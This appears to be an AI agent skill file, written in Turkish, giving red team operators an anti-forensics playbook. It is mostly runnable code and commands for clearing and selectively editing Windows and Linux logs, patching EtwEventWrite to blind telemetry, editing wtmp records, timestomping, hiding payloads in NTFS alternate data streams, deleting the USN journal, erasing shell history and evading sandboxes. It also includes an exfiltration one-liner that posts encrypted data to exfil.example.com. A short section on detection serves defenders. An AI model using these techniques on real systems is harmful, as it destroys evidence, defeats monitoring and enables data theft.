---
name: offensive-anti-forensics
description: "Yetkilendirilmiş tatbikatlarda görev yapan red team operatörleri için anti-forensics (adli tıp karşıtı) ve kanıt imha teknikleri. Windows'ta log temizliğini (wevtutil, Clear-EventLog, ETW provider yamalama) ve Linux'ta (journal kısaltma, utmp/wtmp ikili düzenleme, syslog manipülasyonu) kapsar; zaman çizelgesi (timeline) analizini alt etmek için Timestomp ve SetMACE ile zaman damgası manipülasyonu, payload gizleme için NTFS Alternate Data Streams ve sdelete/shred ile güvenli silme dahil dosya sistemi düzeyinde anti-forensics, canlı forensics'e karşı bellek artefaktı temizliği, MFT kayıtlarını ve USN journal kayıtlarını hedefleyen disk artefaktı manipülasyonu, şifreli C2 kanalları ve DNS-over-HTTPS tünelleme yoluyla ağ forensics'inden kaçınma ve dinamik analiz ortamlarından kaçınmak için anti-VM/sandbox tespiti. Araçlar: Timestomp, wevtutil, sdelete, shred, MimiPenguin, Invoke-Phant0m. …"
---

# Saldırı Odaklı Anti-Forensics

Anti-forensics, bir tatbikat sırasında adli artefaktları manipüle etme, imha etme veya oluşumlarını önleme pratiğidir. Bir red team operatörü olarak her eylemi kanıt üreten bir eylem olarak görürsünüz -- loglar, zaman damgaları, bellek yapıları, disk meta verileri ve ağ yakalamalarının tümü bir hikâye anlatır. Amacınız bu anlatının kontrolünü ele geçirmektir. Bu skill, Windows ve Linux hedeflerde karşılaşacağınız ana kanıt kategorilerini, her biri için manipülasyon tekniklerini ve temizliğiniz eksik kaldığında yetkin bir adli analistin nelere baktığını anlamanız için savunmacı bakış açısını kapsar.

Bir yetki kapsamı altında çalışıyorsunuz. Buradaki her teknik, bu eylemleri hedef sistemlerde gerçekleştirmek için yazılı izne sahip olduğunuzu varsayar. Neyi ve ne zaman temizlediğinizi belgeleyin -- tatbikat raporunuz, blue team'ın tespit taban çizgilerini yeniden kurabilmesi için imha ettiğiniz artefaktları açıklamalıdır.

## Hızlı Akış

1. Payload'ları çalıştırmadan önce log altyapısını keşfedin -- neyin kanıt ürettiğini belirleyin.
2. Telemetri kaynaklarını (ETW, Sysmon, auditd) mümkün olan en erken güvenli fırsatta devre dışı bırakın veya kör edin.
3. İşleminizi mümkün olan yerlerde bellek içi (in-memory) tekniklerle minimum iz bırakarak yürütün.
4. Dokunduğunuz her dosyanın zaman damgalarını, çevredeki dosya sistemi aktivitesine karışacak biçimde değiştirin.
5. Logları seçici biçimde temizleyin veya düzenleyin -- toplu silme, cerrahi değişiklikten daha gürültülüdür.
6. Canlı adli analiz yapılacağına dair gerekçeniz varsa bellek artefaktlarını kaldırın.
7. Temizliğinizi, bir adli analistin inceleyeceği artefaktların aynısını kontrol ederek doğrulayın.

---

## Windows Event Log Temizleme

Windows Event Log'ları, Windows hedeflerde birincil kanıt kaynağıdır. Security, System, PowerShell ve Sysmon/Operational kanalları kimlik doğrulama, süreç oluşturma ve komut yürütme olaylarını kaydeder.

### Wevtutil Yaklaşımı

Temizlik etkinizin etki alanını (blast radius) azaltmak için tüm loglar yerine belirli kanalları temizleyin.

```cmd
rem Clear Security log only
wevtutil cl Security

rem Clear specific channels relevant to your activity
wevtutil cl "Microsoft-Windows-PowerShell/Operational"
wevtutil cl "Microsoft-Windows-Sysmon/Operational"
wevtutil cl "Windows PowerShell"

rem Enumerate all logs to find non-obvious channels
wevtutil el | findstr /i "operational"

rem Export a log before clearing to preserve your own records
wevtutil epl Security C:\Windows\Temp\sec_backup.evtx
wevtutil cl Security
```

### PowerShell Clear-EventLog

```powershell
# Clear classic logs
Clear-EventLog -LogName Security, System, Application

# Clear modern logs via wevtutil wrapper
Get-WinEvent -ListLog * | Where-Object { $_.RecordCount -gt 0 } | ForEach-Object {
    wevtutil cl $_.LogName 2>$null
}

# Selective clearing -- remove only your time window events
# This requires parsing and rewriting, which is complex but less detectable
$targetTime = Get-Date "2026-08-24 03:00"
$events = Get-WinEvent -LogName Security | Where-Object {
    $_.TimeCreated -lt $targetTime -or $_.TimeCreated -gt $targetTime.AddHours(2)
}
# Note: native Windows APIs do not support selective event deletion
# You must clear and rewrite, or use third-party tooling
```

### ETW Provider Yamalama

Event Tracing for Windows, log altyapısının çoğunun temelini oluşturur. ETW provider'ının süreç içinde yamalanması, log üretimini kaynağında engeller; bu, normalde sonradan temizlemekten daha sessizdir.

```csharp
// Patch ntdll!EtwEventWrite in the current process
// This blinds any ETW consumer for events from this process
[DllImport("kernel32.dll")]
static extern bool VirtualProtect(IntPtr addr, UIntPtr size, uint newProt, out uint oldProt);

IntPtr ntdll = GetModuleHandle("ntdll.dll");
IntPtr etwAddr = GetProcAddress(ntdll, "EtwEventWrite");
// Overwrite first byte with RET (0xC3)
uint oldProtect;
VirtualProtect(etwAddr, (UIntPtr)1, 0x40, out oldProtect);
Marshal.WriteByte(etwAddr, 0xC3);
VirtualProtect(etwAddr, (UIntPtr)1, oldProtect, out oldProtect);
```

```powershell
# Invoke-Phant0m: Kill threads responsible for Event Log Service
# This stops log writing without stopping the service itself
# The service appears running but no events are recorded
Import-Module .\Invoke-Phant0m.ps1
Invoke-Phant0m
```

---

## Linux Log Temizleme

Linux log altyapısı dağıtıma ve yapılandırmaya göre değişir. syslog/rsyslog, systemd journal, auth logları ve utmp/wtmp/btmp ikili dosyalarında saklanan giriş kayıtlarını hesaba katmalısınız.

### Syslog ve Auth Log Manipülasyonu

```bash
# Truncate rather than delete -- preserves inode and avoids alerting on missing files
truncate -s 0 /var/log/syslog
truncate -s 0 /var/log/auth.log
truncate -s 0 /var/log/messages
truncate -s 0 /var/log/secure

# Selective removal -- strip lines matching your source IP
sed -i '/10\.10\.14\.5/d' /var/log/auth.log
sed -i '/10\.10\.14\.5/d' /var/log/syslog

# Remove entries within a time window from auth.log
sed -i '/Aug 24 03:0[0-9]/d' /var/log/auth.log
sed -i '/Aug 24 03:1[0-9]/d' /var/log/auth.log

# Handle rotated logs
for f in /var/log/auth.log.* /var/log/syslog.*; do
    if file "$f" | grep -q gzip; then
        gunzip "$f"
        sed -i '/10\.10\.14\.5/d' "${f%.gz}"
        gzip "${f%.gz}"
    else
        sed -i '/10\.10\.14\.5/d' "$f"
    fi
done
```

### Systemd Journal Temizleme

```bash
# Flush and rotate, then vacuum
journalctl --flush --rotate
journalctl --vacuum-time=1s

# Alternative: remove journal files directly
rm -rf /var/log/journal/*
systemctl restart systemd-journald

# Selective approach: vacuum to a small size to keep recent benign entries
journalctl --vacuum-size=10M
```

### utmp/wtmp/btmp İkili Düzenleme

Bu ikili dosyalar oturum açma (login) kayıtlarını tutar. `last` ve `who` gibi araçlar bunları okur. Bunları sed ile düzenleyemezsiniz -- özel araçlara veya doğrudan ikili (binary) manipülasyona ihtiyacınız vardır.

```c
/* utmp_editor.c -- remove a specific entry from utmp/wtmp
 * Compile: gcc -o utmp_editor utmp_editor.c
 * Usage: ./utmp_editor /var/log/wtmp username_to_remove */
#include <stdio.h>
#include <string.h>
#include <utmp.h>

int main(int argc, char *argv[]) {
    if (argc != 3) return 1;
    FILE *fp = fopen(argv[1], "r+b");
    FILE *tmp = fopen("/tmp/.utmp_clean", "wb");
    struct utmp entry;
    while (fread(&entry, sizeof(entry), 1, fp) == 1) {
        if (strncmp(entry.ut_user, argv[2], UT_NAMESIZE) != 0) {
            fwrite(&entry, sizeof(entry), 1, tmp);
        }
    }
    fclose(fp); fclose(tmp);
    rename("/tmp/.utmp_clean", argv[1]);
    return 0;
}
```

```bash
# Quick approach using utmpdump (available on most distros)
utmpdump /var/log/wtmp > /tmp/wtmp.txt
grep -v "your_username" /tmp/wtmp.txt > /tmp/wtmp_clean.txt
utmpdump -r < /tmp/wtmp_clean.txt > /var/log/wtmp
rm /tmp/wtmp.txt /tmp/wtmp_clean.txt
```

---

## Zaman Damgası Manipülasyonu

Adli zaman çizelgesi analizi, dosya sistemindeki değiştirme, erişim, oluşturma ve kayıt-değiştirme (MACE) zamanlarını birbirleriyle korele eder. Bu zaman damgalarını manipüle etmek, zaman çizelgesi yeniden kurmayı alt eder veya zorlaştırır.

### Windows Timestomp

```powershell
# Native PowerShell timestamp modification
$file = Get-Item C:\Windows\Temp\payload.exe
$file.CreationTime = "01/15/2025 08:30:00"
$file.LastWriteTime = "01/15/2025 08:30:00"
$file.LastAccessTime = "01/15/2025 08:30:00"

# Match timestamps to a legitimate system file
$ref = Get-Item C:\Windows\System32\notepad.exe
$target = Get-Item C:\Windows\Temp\payload.exe
$target.CreationTime = $ref.CreationTime
$target.LastWriteTime = $ref.LastWriteTime
$target.LastAccessTime = $ref.LastAccessTime
```

```powershell
# Metasploit Timestomp via Meterpreter
# meterpreter> timestomp C:\\Windows\\Temp\\payload.exe -f C:\\Windows\\System32\\notepad.exe
# This copies all MACE values from notepad.exe to your payload

# SetMACE via direct NTFS manipulation (bypasses standard API logging)
# Requires raw NTFS access -- tools like SetMACE modify $STANDARD_INFORMATION
# and $FILE_NAME attributes in the MFT directly
```

### Linux Zaman Damgası Manipülasyonu

```bash
# Set specific timestamps using touch
touch -t 202501150830.00 /tmp/payload
touch -a -t 202501150830.00 /tmp/payload  # access time only
touch -m -t 202501150830.00 /tmp/payload  # modification time only

# Clone timestamps from a reference file
touch -r /usr/bin/ssh /tmp/payload

# Modify ctime (change time) -- requires debugfs on ext4
# ctime cannot be set via standard APIs, which forensic analysts know
debugfs -w /dev/sda1 -R "set_inode_field /tmp/payload ctime 202501150830"

# Recursive timestamp normalization for a directory of tools
find /opt/tools -type f -exec touch -r /usr/bin/ls {} \;
```

---

## Dosya Sistemi Anti-Forensics

### NTFS Alternate Data Streams

NTFS ADS, dosyanın görünür boyutunu veya içeriğini değiştirmeden ona veri eklemenizi sağlar. Standart dizin listelemeleri ADS içeriğini göstermez.

```cmd
rem Hide payload in an ADS attached to a benign file
type payload.exe > C:\Users\Public\Documents\readme.txt:payload.exe

rem Execute from ADS (varies by Windows version and payload type)
wmic process call create "C:\Users\Public\Documents\readme.txt:payload.exe"

rem List ADS on a file
dir /r C:\Users\Public\Documents\readme.txt

rem PowerShell ADS operations
Set-Content -Path "C:\Users\Public\readme.txt" -Stream "hidden" -Value "config data"
Get-Content -Path "C:\Users\Public\readme.txt" -Stream "hidden"
Get-Item -Path "C:\Users\Public\readme.txt" -Stream *
```

### Güvenli Silme

```cmd
rem Windows: SDelete from Sysinternals
sdelete -p 3 C:\Windows\Temp\payload.exe
sdelete -p 3 -s C:\Windows\Temp\tools\

rem Cipher /w overwrites deallocated space on a volume
cipher /w:C:\Windows\Temp
```

```bash
# Linux: shred overwrites file content before unlinking
shred -vfz -n 3 /tmp/payload

# Secure delete then remove
shred -u /tmp/payload

# Overwrite free space on a partition
dd if=/dev/urandom of=/tmp/wipe_free bs=1M 2>/dev/null; rm /tmp/wipe_free
sync

# For SSDs, TRIM complicates recovery but does not guarantee destruction
fstrim -v /
```

---

## Disk Artefaktı Manipülasyonu

### MFT ve USN Journal

NTFS Master File Table, silinmiş dosyalar dahil her dosyanın meta verilerini kaydeder. USN (Update Sequence Number) Journal, bir disk birimindeki (volume) her dosya değişikliğini günlüğe kaydeder. İkisi de yüksek değerli adli kaynaklardır.

```cmd
rem Delete the USN Journal (requires admin)
fsutil usn deletejournal /d C:

rem Query USN journal to understand what it recorded about your activity
fsutil usn readjournal C: csv > usn_dump.csv
findstr /i "payload" usn_dump.csv

rem Disable USN journal creation on a volume
fsutil usn deletejournal /n C:
```

```powershell
# MFT entries for deleted files persist until overwritten
# Filling the volume forces MFT entry reuse
$stream = [System.IO.File]::Create("C:\Windows\Temp\filler.bin")
$buffer = New-Object byte[] (1024 * 1024)
try { while ($true) { $stream.Write($buffer, 0, $buffer.Length) } }
catch { $stream.Close(); Remove-Item "C:\Windows\Temp\filler.bin" }
```

---

## Bellek Artefaktı Temizliği

Canlı adli analiz ve bellek yakalamaları, süreç belleğinden kimlik bilgilerini, komut geçmişini, yüklenmiş modülleri ve ağ bağlantılarını geri kurtarabilir.

```powershell
# Clear PowerShell command history
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
[Microsoft.PowerShell.PSConsoleReadLine]::ClearHistory()
Set-PSReadlineOption -HistorySaveStyle SaveNothing

# Remove credential artifacts from LSASS (risky -- may crash the process)
# Preferred: avoid dumping creds to disk in the first place -- use in-memory-only tools
```

```bash
# Clear bash history for current session
unset HISTFILE
export HISTSIZE=0
history -c
rm -f ~/.bash_history

# Prevent history writing for the session
set +o history

# Clear in-memory credentials (if using SSH agent)
ssh-add -D

# Overwrite /proc/self artifacts is not directly possible
# Instead, exec into a new process to shed memory artifacts
exec bash --norc --noprofile
```

---

## Ağ Adli Analizinden Kaçınma

Ağ yakalamaları, akış (flow) verileri ve DNS logları, C2 iletişimini, yanal hareketi (lateral movement) ve veri sızdırmayı (data exfiltration) ortaya çıkarabilir. Bunlardan kaçınmanın yolu trafiği şifrelemek, meşru protokollere karışmak ve güvenilir altyapı kullanmaktır.

```yaml
# DNS-over-HTTPS for C2 resolution -- avoids DNS logging at the network layer
# Example: configure a tool to resolve C2 domains via DoH
doh_resolvers:
  - https://cloudflare-dns.com/dns-query
  - https://dns.google/dns-query

# Encapsulate C2 in HTTPS to blend with legitimate web traffic
# Use domain fronting or legitimate CDN endpoints
# See offensive-c2-frameworks skill for detailed C2 traffic shaping
```

```bash
# SSH tunneling to encrypt lateral movement traffic
ssh -D 9050 -f -N pivot@10.10.10.5
proxychains nmap -sT 172.16.0.0/24

# Encrypt exfiltrated data before transfer
tar czf - /sensitive/data | openssl enc -aes-256-cbc -pbkdf2 -pass pass:ExfilKey | \
    curl -X POST -H "Content-Type: application/octet-stream" --data-binary @- https://exfil.example.com/upload
```

---

## Anti-VM ve Sandbox Tespiti

Kötücül yazılım (malware) sandbox'larının ve adli analiz VM'lerinin tespit edilebilir karakteristikleri vardır. Red team tatbikatları sırasında payload'larınızın analiz ortamlarında farklı davranmasını -- ya da hiç davranmamasını -- gerekebilir.

```csharp
// Common VM detection checks
using System.Management;

public static bool IsVirtualMachine() {
    using (var searcher = new ManagementObjectSearcher(
        "SELECT * FROM Win32_ComputerSystem")) {
        foreach (var item in searcher.Get()) {
            string manufacturer = item["Manufacturer"]?.ToString().ToLower() ?? "";
            string model = item["Model"]?.ToString().ToLower() ?? "";
            if (manufacturer.Contains("vmware") || manufacturer.Contains("virtual") ||
                model.Contains("virtual") || manufacturer.Contains("xen"))
                return true;
        }
    }
    // Check for VM-specific processes
    string[] vmProcesses = { "vmtoolsd", "vmwaretray", "vboxservice", "vboxtray" };
    foreach (var proc in Process.GetProcesses()) {
        if (Array.Exists(vmProcesses, p => proc.ProcessName.ToLower().Contains(p)))
            return true;
    }
    return false;
}
```

```powershell
# Quick sandbox evasion checks
$checks = @{
    LowMemory    = (Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory -lt 2GB
    FewCores     = (Get-CimInstance Win32_Processor).NumberOfCores -lt 2
    SmallDisk    = (Get-CimInstance Win32_DiskDrive | Measure-Object -Property Size -Sum).Sum -lt 60GB
    RecentBoot   = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime -gt (Get-Date).AddMinutes(-5)
    NoUserFiles  = (Get-ChildItem "$env:USERPROFILE\Documents" -ErrorAction SilentlyContinue).Count -lt 3
}
if ($checks.Values -contains $true) {
    Write-Host "Potential sandbox detected"
    exit
}
```

---

## Tespit / Savunmacı Bakış Açısı

Adli analistler ve SOC ekipleri aşağıdaki anti-forensic aktivite göstergelerini arar:

- **Event Log boşlukları**: Event ID 1102 (Security log temizlendi) ve Event ID 104 (System log temizlendi) kendileri de loglanır. Log temizleme, temizlik eyleminin kendi kanıt izini oluşturur.
- **Zaman damgası tutarsızlıkları**: MFT'deki eşleşmeyen $STANDARD_INFORMATION ve $FILE_NAME zaman damgaları timestomping'i işaret eder. $FILE_NAME niteliği (attribute) değiştirmesi daha zordur ve sıklıkla orijinal değerleri korur.
- **USN Journal silinmesi**: USN journal'ın yokluğu veya oluşturulma tarihi çok yakın olan bir journal, kasıtlı imhayı işaret eder.
- **Log dosyası boyutu anomalileri**: Değiştirilme zamanı yakın ama boyutu sıfır veya minimal olan bir log dosyası, kısaltma (truncation) işaret eder.
- **Kabuk (shell) geçmişi boşlukları**: Eksik .bash_history veya değiştirilme zamanı yakın ama içeriği olmayan bir history dosyası.
- **Sysmon EventID 2**, dosya oluşturma zamanı değişikliklerini kaydeder ve timestomp işlemlerini doğrudan tespit eder.
- **ETW yama tespiti**: ntdll'yi, EtwEventWrite'teki inline hook'lar veya RET komutları için taramak.
- **ADS keşfi**: Streams.exe (Sysinternals) veya PowerShell Get-Item -Stream gibi araçlar alternate data stream'leri numaralandırır.
- **Prefetch ve Shimcache**: Bu Windows artefaktları, çalıştırılabilir dosya silindikten sonra bile kalıcıdır ve temizlik sırasında sıklıkla gözden kaçırılır.

---

## Tatbikat Cheat Sheet'i

| Artefakt Kategorisi    | Windows Tekniği                       | Linux Tekniği                        | MITRE ID |
|------------------------|---------------------------------------|--------------------------------------|----------|
| Event/Syslog temizleme | wevtutil cl / Clear-EventLog          | truncate -s 0 / sed -i               | T1070.001 |
| Login kayıtları        | Yok (Security log)                    | utmpdump düzenleme / wtmp binary edit| T1070.002 |
| Komut geçmişi          | Remove PSReadline history             | unset HISTFILE / history -c          | T1070.003 |
| Dosya silme            | sdelete / cipher /w                   | shred -u / dd overwrite              | T1070.004 |
| Timestomping           | PowerShell Set / Timestomp / SetMACE  | touch -r / debugfs ctime             | T1070.006 |
| ETW kör etme           | Patch EtwEventWrite / Invoke-Phant0m  | Yok                                  | T1562.001 |
| NTFS ADS gizleme       | type > file:stream                    | Yok (benzeri için ext4 xattr)        | T1564.004 |
| Disk artefaktları      | fsutil usn deletejournal              | debugfs / fstrim                     | T1070.008 |
| Ağdan kaçınma          | HTTPS C2 / DoH                        | SSH tünelleri / şifreli exfil        | T1573    |
| VM/Sandbox tespiti     | WMI sorguları / süreç kontrolleri     | dmidecode / lshw kontrolleri         | T1497.001 |

---

## Temel Kaynaklar

- MITRE ATT&CK T1070 - Indicator Removal: https://attack.mitre.org/techniques/T1070/
- MITRE ATT&CK T1027 - Obfuscated Files or Information: https://attack.mitre.org/techniques/T1027/
- MITRE ATT&CK T1497 - Virtualization/Sandbox Evasion: https://attack.mitre.org/techniques/T1497/
- SANS Digital Forensics and Incident Response: https://www.sans.org/digital-forensics-incident-response/
- Anti-Forensics Techniques (SANS Whitepaper): https://www.sans.org/white-papers/
- Invoke-Phant0m: https://github.com/hlldz/Invoke-Phant0m
- Timestomp (Metasploit): https://docs.metasploit.com/
- SDelete (Sysinternals): https://docs.microsoft.com/en-us/sysinternals/downloads/sdelete
- NTFS Alternate Data Streams: https://docs.microsoft.com/en-us/archive/blogs/askcore/alternate-data-streams-in-ntfs
